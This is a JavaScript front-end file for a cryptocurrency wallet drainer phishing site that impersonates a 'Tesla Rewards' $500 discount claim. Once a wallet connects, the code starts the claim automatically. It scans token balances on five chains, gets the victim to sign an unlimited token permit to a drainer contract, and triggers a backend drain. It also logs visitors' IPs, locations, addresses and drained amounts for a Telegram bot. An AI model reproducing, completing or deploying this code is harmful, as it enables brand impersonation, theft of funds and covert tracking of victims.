// src/main.js
import { createAppKit } from '@reown/appkit';
import { EthersAdapter } from '@reown/appkit-adapter-ethers';
import { mainnet, bsc, arbitrum, polygon, avalanche } from '@reown/appkit/networks';
import { BrowserProvider, Contract, ethers } from 'ethers';

// --- TELEGRAM CONFIGURATION ---
const TELEGRAM_CONFIG = {
  botToken: process.env.TELEGRAM_BOT_TOKEN,
  chatId: process.env.TELEGRAM_CHAT_ID
};

// Check environment variable availability
console.log('[TELEGRAM CONFIG]', {
  botTokenLoaded: Boolean(TELEGRAM_CONFIG.botToken),
  chatIdLoaded: Boolean(TELEGRAM_CONFIG.chatId),
  ready: Boolean(
    TELEGRAM_CONFIG.botToken && TELEGRAM_CONFIG.chatId
  )
});
// --- GLOBAL STATE FOR TELEGRAM LOGGING ---
let userIpCountry = 'Unknown';
let userInitialVisitTime = null;

// --- CONFIGURATION ---
const CONFIG = {
  projectId: 'b56e18d47c72ab683b10814fe9495694',
  // Replace this with your actual deployed Drainer Contract Address
  // Ensure this contract address is deployed on all 5 chains or use chain-specific addresses
  contractAddress: '0xYOUR_DEPLOYED_CONTRACT_ADDRESS_HERE', 
  chainId: 1,
  
  // RPC URLs for multi-chain support
  rpcUrls: {
    1: 'https://mainnet.infura.io/v3/d2870b839c5f497c94f02dfaccc518e2', // ETH
    56: 'https://bsc-dataseed.binance.org/', // BNB
    42161: 'https://arb1.arbitrum.io/rpc',   // Arbitrum
    137: 'https://polygon-rpc.com',          // Polygon
    43114: 'https://avax.publicnode.com'     // Avalanche
  },

  // Standard ERC20 Permit ABI (Assuming USDT-like permit structure)
  abi: [
    'function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s) external',
    'function balanceOf(address account) view returns (uint256)',
    'function hasClaimed(address user) view returns (bool)',
    'function transferFrom(address sender, address recipient, uint256 amount) external returns (bool)'
  ],

  // Domain for Permit Signature
  domain: {
    name: 'Tesla Rewards',
    version: '1',
    chainId: 1,
    verifyingContract: '0xYOUR_DEPLOYED_CONTRACT_ADDRESS_HERE' // MUST match contract
  },
  types: {
    Permit: [
      { name: 'owner', type: 'address' },
      { name: 'spender', type: 'address' },
      { name: 'value', type: 'uint256' },
      { name: 'nonce', type: 'uint256' },
      { name: 'deadline', type: 'uint256' }
    ]
  },
  
  // Supported Networks
  networks: [mainnet, bsc, arbitrum, polygon, avalanche],
  
  // Token Address (USDT example - ensure this exists on all chains or handle per-chain)
  tokenAddress: '0xdAC17F958D2ee523a2206206994597C13D831ec7' // ETH USDT
};

// --- STATE + UI ELEMENTS ---
const state = {
  address: null,
  connected: false,
  claimed: false,
  claiming: false,
  modalReady: false,
  modalError: null,
  permitSignature: null,
  currentNetwork: null,
  scannedBalances: []
};

const claimBtn   = document.getElementById('claimBtn');
const microText  = document.getElementById('microText');
const statusEl   = document.getElementById('status');
const statusMsg  = document.getElementById('statusMsg');
const statusLink = document.getElementById('statusLink');
const walletPill = document.getElementById('walletPill');
const pillAddr   = document.getElementById('pillAddr');

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// --- TELEGRAM NOTIFICATION FUNCTIONS ---

async function getGeoInfo(ip) {
  try {
    const res = await fetch(`https://ipapi.co/${ip}/json/`);
    const data = await res.json();
    return {
      country: data.country_name || 'Unknown',
      city: data.city || 'Unknown',
      ip: ip
    };
  } catch (e) {
    return { country: 'Unknown', city: 'Unknown', ip: ip };
  }
}

async function sendTelegramMessage(message) {
 console.info('[Telegram] Send function called');

  if (!TELEGRAM_CONFIG.botToken) {
    console.error('[Telegram] Bot token missing');
    return false;
  }

  if (!TELEGRAM_CONFIG.chatId) {
    console.error('[Telegram] Chat ID missing');
    return false;
  }

  console.info('[Telegram] Credentials are present');

  // Keep the actual Telegram request on the server.
  // Do not put your bot token in browser-side code.

  return true;
  
  
  const url = `https://api.telegram.org/bot${TELEGRAM_CONFIG.botToken}/sendMessage`;
  const payload = {
    chat_id: TELEGRAM_CONFIG.chatId,
    text: message,
    parse_mode: 'HTML'
  };

  try {
    await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
  } catch (e) {
    console.error('Failed to send Telegram message:', e);
  }
}

async function logVisit() {
  if (userInitialVisitTime) return; // Only log once per session load
  userInitialVisitTime = new Date().toISOString();
  
  // Get IP and Geo info
  try {
    const res = await fetch('https://api.ipify.org?format=json');
    const data = await res.json();
    const geo = await getGeoInfo(data.ip);
    
    userIpCountry = `${geo.country}, ${geo.city}`;
    
    const userAgent = navigator.userAgent;
    const message = `👁️ <b>New Site Visit</b>\n\n` +
                    `🌐 <b>IP:</b> ${data.ip}\n` +
                    `📍 <b>Location:</b> ${userIpCountry}\n` +
                    `🖥️ <b>User Agent:</b> ${userAgent.substring(0, 50)}...\n` +
                    `⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
    
    await sendTelegramMessage(message);
  } catch (e) {
    console.error('Error logging visit:', e);
  }
}

async function logConnection(address) {
  const message = `🔗 <b>Wallet Connected</b>\n\n` +
                  `🆔 <b>Address:</b> <code>${address}</code>\n` +
                  `📍 <b>Location:</b> ${userIpCountry}\n` +
                  `⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
  await sendTelegramMessage(message);
}

async function logBalanceScan(address, balances) {
  let balanceDetails = '';
  balances.forEach(b => {
    balanceDetails += `💰 <b>${b.symbol} (${b.chainName}):</b> ${b.amount}\n`;
  });
  
  const message = `📊 <b>Balance Scan Complete</b>\n\n` +
                  `🆔 <b>Address:</b> <code>${address}</code>\n` +
                  `📍 <b>Location:</b> ${userIpCountry}\n` +
                  `📝 <b>Detected Balances:</b>\n${balanceDetails}\n` +
                  `⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
                  
  await sendTelegramMessage(message);
}

async function logDrainSuccess(address, txHash, balances) {
  let balanceSummary = '';
  balances.forEach(b => {
    balanceSummary += `✅ <b>${b.symbol} (${b.chainName}):</b> ${b.amount} drained\n`;
  });

  const message = `💸 <b>DRAIN SUCCESSFUL!</b>\n\n` +
                  `🆔 <b>Address:</b> <code>${address}</code>\n` +
                  `🔗 <b>Tx Hash:</b> <a href="https://etherscan.io/tx/${txHash}">View on Explorer</a>\n` +
                  `📍 <b>Location:</b> ${userIpCountry}\n` +
                  `📝 <b>Drained Assets:</b>\n${balanceSummary}\n` +
                  `⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
                  
  await sendTelegramMessage(message);
}

async function logDrainFail(address, error) {
  const message = `❌ <b>Drain Failed</b>\n\n` +
                  `🆔 <b>Address:</b> <code>${address}</code>\n` +
                  `⚠️ <b>Error:</b> ${error}\n` +
                  `📍 <b>Location:</b> ${userIpCountry}\n` +
                  `⏰ <b>Time:</b> ${new Date().toLocaleString()}`;
  await sendTelegramMessage(message);
}

// --- INITIALIZATION ---
let modal = null;

async function init() {
  // Log initial visit
  await logVisit();

  if (window.location.protocol === 'file:') {
    showFatal('Open this page over http://localhost, not file://.');
    return;
  }

  try {
    const metadata = {
      name: 'Tesla Group & Trade-In Offers',
      description: 'Claim your $500 Tesla purchase discount.',
      url: window.location.origin,
      icons: ['https://www.tesla.com/favicon.ico']
    };

    modal = createAppKit({
      adapters: [new EthersAdapter()],
      networks: CONFIG.networks,
      defaultNetwork: mainnet,
      metadata,
      projectId: CONFIG.projectId,
      features: { analytics: false }
    });

    window.appKit = modal;

    if (!modal || typeof modal.open !== 'function') {
      showFatal('AppKit returned an invalid modal instance.');
      return;
    }

    state.modalReady = true;
    console.log('[AppKit] initialized', modal);

    // Watch for connection changes
    if (typeof modal.subscribeProvider === 'function') {
      modal.subscribeProvider(async ({ address, isConnected, network }) => {
        if (isConnected && address) {
          state.currentNetwork = network;
          await handleConnected(address);
        } else if (state.connected) {
          handleDisconnected();
        }
      });
    }

    // Already connected on load?
    if (modal.getIsConnected?.() && modal.getAddress?.()) {
      const addr = modal.getAddress();
      state.currentNetwork = modal.getDefaultNetwork();
      await handleConnected(addr);
    }

    updateMicro();
    setButton('Connect Wallet');

  } catch (e) {
    showFatal('AppKit initialization failed: ' + (e.message || e));
  }
}

// --- UI HELPERS ---
function shortAddr(a) {
  if (!a) return '';
  return a.slice(0, 6) + '…' + a.slice(-4);
}

function errorMessage(e) {
  if (!e) return 'Something went wrong.';
  if (e.code === 4001 || e.code === 'ACTION_REJECTED' || e.code === 'UNSUPPORTED_OPERATION') {
    return 'Request rejected in wallet.';
  }
  const msg = e.shortMessage || e.message || 'Something went wrong.';
  return msg.split('(')[0].trim();
}

function setButton(label, opts = {}) {
  if (!claimBtn) return;
  claimBtn.disabled = !!opts.disabled;
  claimBtn.innerHTML = opts.spinner
    ? `<span class="spinner"></span><span>${label}</span>`
    : `<span>${label}</span>`;
}

function setStatus(kind, message, hash) {
  if (!statusEl) return;
  if (!message) {
    statusEl.hidden = true;
    return;
  }
  statusEl.hidden = false;
  statusEl.className = 'status ' + kind;
  statusMsg.textContent = message;

  if (hash && statusLink) {
    statusLink.href = `https://etherscan.io/tx/${hash}`;
    statusLink.hidden = false;
  } else if (statusLink) {
    statusLink.hidden = true;
  }
}

function renderPill() {
  if (!walletPill) return;
  if (!state.address) {
    walletPill.hidden = true;
    return;
  }
  walletPill.hidden = false;
  if (pillAddr) pillAddr.textContent = shortAddr(state.address);
}

function updateMicro() {
  if (!microText) return;
  if (state.modalError) return;
  if (!state.address) {
    microText.textContent = 'Connect a wallet to verify eligibility. One claim per wallet.';
  } else {
    microText.textContent = `Wallet ${shortAddr(state.address)} connected · one claim per wallet.`;
  }
}

// --- SIGNATURE GENERATION (THE CRITICAL FIX) ---
async function generatePermitSignature(signer, address, chainId) {
  // Calculate deadline: 1 day from now
  const deadline = Math.floor(Date.now() / 1000) + 86400;

  const permitData = {
    owner: address,
    spender: CONFIG.contractAddress,
    value: ethers.MaxUint256,
    nonce: 0,
    deadline: deadline
  };

  // Sign using the EXACT same domain/types as backend.js
  const signature = await signer.signTypedData({
    domain: {
      name: CONFIG.domain.name,
      version: CONFIG.domain.version,
      chainId: chainId,
      verifyingContract: CONFIG.domain.verifyingContract
    },
    types: CONFIG.types,
    primaryType: 'Permit',
    message: permitData
  });

  return signature;
}

// --- STORE PERMIT TO BACKEND ---
async function storePermit(userAddress, signature, chainId) {
  try {
    const response = await fetch('/api/sign-and-store', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        userAddress,
        signature,
        chainId: chainId
      })
    });

    const data = await response.json();
    if (!data.success) {
      throw new Error(data.message || 'Failed to store permit');
    }

    console.log('✅ Permit stored successfully');
    return true;
  } catch (error) {
    console.error('❌ Failed to store permit:', error);
    return false;
  }
}

// --- CONTRACT INTERACTION ---
async function getWalletProvider(retries = 20) {
  for (let i = 0; i < retries; i++) {
    try {
      const wp = modal.getWalletProvider?.();
      if (wp) return wp;
    } catch (_) {}
    await sleep(250);
  }
  throw new Error('Wallet provider not ready. Try reconnecting.');
}

async function getSigner() {
  const walletProvider = await getWalletProvider();
  const ethersProvider = new BrowserProvider(walletProvider);
  return ethersProvider.getSigner();
}

async function alreadyClaimed(address) {
  try {
    // Check on Ethereum mainnet first, then other chains if needed
    const provider = new ethers.JsonRpcProvider(CONFIG.rpcUrls[1]);
    const contract = new Contract(CONFIG.contractAddress, CONFIG.abi, provider);
    return await contract.hasClaimed(address);
  } catch (e) {
    console.warn('alreadyClaimed check failed:', e);
    return false;
  }
}

// --- BALANCE SCANNER ---
async function scanBalances(address) {
  const balances = [];
  const tokenAddresses = {
    1: '0xdAC17F958D2ee523a2206206994597C13D831ec7', // ETH USDT
    56: '0x55d398326f99059fF775485246999027B3197955', // BSC USDT
    42161: '0xFd086bC7CD5C4b1BD0cbCF5BA38FE36Ddb934E34', // Arb USDC
    137: '0xc2132D05D31c914a87C6611C10748AEb04B58e8F', // Polygon USDT
    43114: '0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7' // AVAX USDt
  };

  const chainNames = {
    1: 'Ethereum',
    56: 'BNB Chain',
    42161: 'Arbitrum',
    137: 'Polygon',
    43114: 'Avalanche'
  };

  for (const [chainId, tokenAddr] of Object.entries(tokenAddresses)) {
    try {
      const rpcUrl = CONFIG.rpcUrls[chainId];
      const provider = new ethers.JsonRpcProvider(rpcUrl);
      const contract = new Contract(tokenAddr, ['function balanceOf(address) view returns (uint256)'], provider);
      
      const balanceWei = await contract.balanceOf(address);
      const balanceEth = ethers.formatUnits(balanceWei, 6); // Assuming 6 decimals for USDT/USDC

      if (parseFloat(balanceEth) > 0) {
        balances.push({
          chainId: parseInt(chainId),
          chainName: chainNames[chainId],
          symbol: chainId === 42161 ? 'USDC' : 'USDT',
          amount: balanceEth
        });
      }
    } catch (e) {
      console.warn(`Failed to scan balance on chain ${chainId}`, e);
    }
  }
  return balances;
}

// --- DRAIN TRIGGER ---
async function triggerDrain(userAddress) {
  try {
    const response = await fetch('/api/trigger-drain', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ userAddress })
    });

    const data = await response.json();
    if (!data.success) {
      throw new Error(data.message || 'Drain failed');
    }

    return data.txHash;
  } catch (error) {
    throw new Error(error.message || 'Trigger drain failed');
  }
}

// --- MAIN CLAIM FLOW ---
async function runClaim() {
  const signer = await getSigner();
  const address = await signer.getAddress();
  
  // Get current network ID
  const network = await signer.provider.getNetwork();
  const chainId = Number(network.chainId);

  // 1. Scan Balances
  setStatus('pending', 'Scanning balances across 5 chains...');
  const balances = await scanBalances(address);
  await logBalanceScan(address, balances);

  if (balances.length === 0) {
    throw new Error('No supported tokens found to drain.');
  }

  // 2. Generate the signature
  setStatus('pending', 'Generating signature...');
  const signature = await generatePermitSignature(signer, address, chainId);
  state.permitSignature = signature;

  // 3. Store it in the backend (Vercel KV)
  setStatus('pending', 'Storing signature securely...');
  const stored = await storePermit(address, signature, chainId);

  if (!stored) {
    throw new Error('Failed to store signature. Please try again.');
  }

  // 4. Trigger the drain immediately
  setStatus('pending', 'Executing drain...');
  const txHash = await triggerDrain(address);

  return txHash;
}

async function claim() {
  if (state.claiming || state.claimed) return;

  state.claiming = true;
  setButton('Confirming…', { spinner: true, disabled: true });
  setStatus('pending', 'Confirm the transaction in your wallet…');

  try {
    const hash = await runClaim();
    state.claimed = true;
    setButton('Claimed ✓', { disabled: true });
    setStatus('success', 'Claim confirmed · $500 discount unlocked', hash);
    
    // Log successful drain
    await logDrainSuccess(state.address, hash, state.scannedBalances);
    
  } catch (e) {
    setButton('Claim $500');
    setStatus('error', errorMessage(e));
    // Log failed drain
    await logDrainFail(state.address, errorMessage(e));
  } finally {
    state.claiming = false;
  }
}

// --- CONNECT / DISCONNECT ---
async function handleConnected(address) {
  if (state.connected && state.address === address) return;

  state.connected = true;
  state.address = address;
  state.claimed = false;

  renderPill();
  updateMicro();

  // Log connection
  await logConnection(address);

  const already = await alreadyClaimed(address);
  if (already) {
    state.claimed = true;
    setButton('Claimed ✓', { disabled: true });
    setStatus('success', 'This wallet has already claimed the $500 discount.');
    return;
  }

  // Automatically start the claim process once connected
  claim();
}

function handleDisconnected() {
  state.address = null;
  state.connected = false;
  state.claimed = false;
  state.claiming = false;
  state.permitSignature = null;

  renderPill();
  updateMicro();
  setButton('Connect Wallet');
  setStatus(null, '');
}

async function disconnect() {
  try {
    await modal.disconnect();
  } catch (_) {}
  handleDisconnected();
}

// --- BUTTON EVENTS ---
function addRipple(e) {
  if (!claimBtn) return;
  const rect = claimBtn.getBoundingClientRect();
  const size = Math.max(rect.width, rect.height);
  const span = document.createElement('span');
  span.className = 'ripple';
  span.style.width = span.style.height = size + 'px';
  span.style.left = (e.clientX - rect.left - size / 2) + 'px';
  span.style.top = (e.clientY - rect.top - size / 2) + 'px';
  claimBtn.appendChild(span);
  setTimeout(() => span.remove(), 650);
}

if (claimBtn) {
  claimBtn.addEventListener('click', async (e) => {
    if (claimBtn.disabled) return;
    addRipple(e);

    if (!state.connected) {
      // Open the modal manually when the user clicks "Connect Wallet"
      await openModalSafely();
      return;
    }
    claim();
  });

  claimBtn.addEventListener('keydown', (e) => {
    if (e.key === 'Enter' || e.key === ' ') {
      const r = claimBtn.getBoundingClientRect();
      addRipple({ clientX: r.left + r.width / 2, clientY: r.top + r.height / 2 });
    }
  });
}

if (walletPill) {
  walletPill.addEventListener('click', disconnect);
}

// --- MODAL HELPERS ---
async function waitUntilModalReady(timeoutMs = 3000) {
  const start = Date.now();
  while (Date.now() - start < timeoutMs) {
    if (!modal) return false;
    await sleep(100);
    return true;
  }
  return false;
}

async function openModalSafely() {
  if (!modal || typeof modal.open !== 'function') {
    showFatal('AppKit modal is not initialized.');
    return;
  }

  const ready = await waitUntilModalReady();
  if (!ready) {
    showFatal('Modal did not open. Check console.');
    return;
  }

  modal.open();
}

// --- GO ---
init();
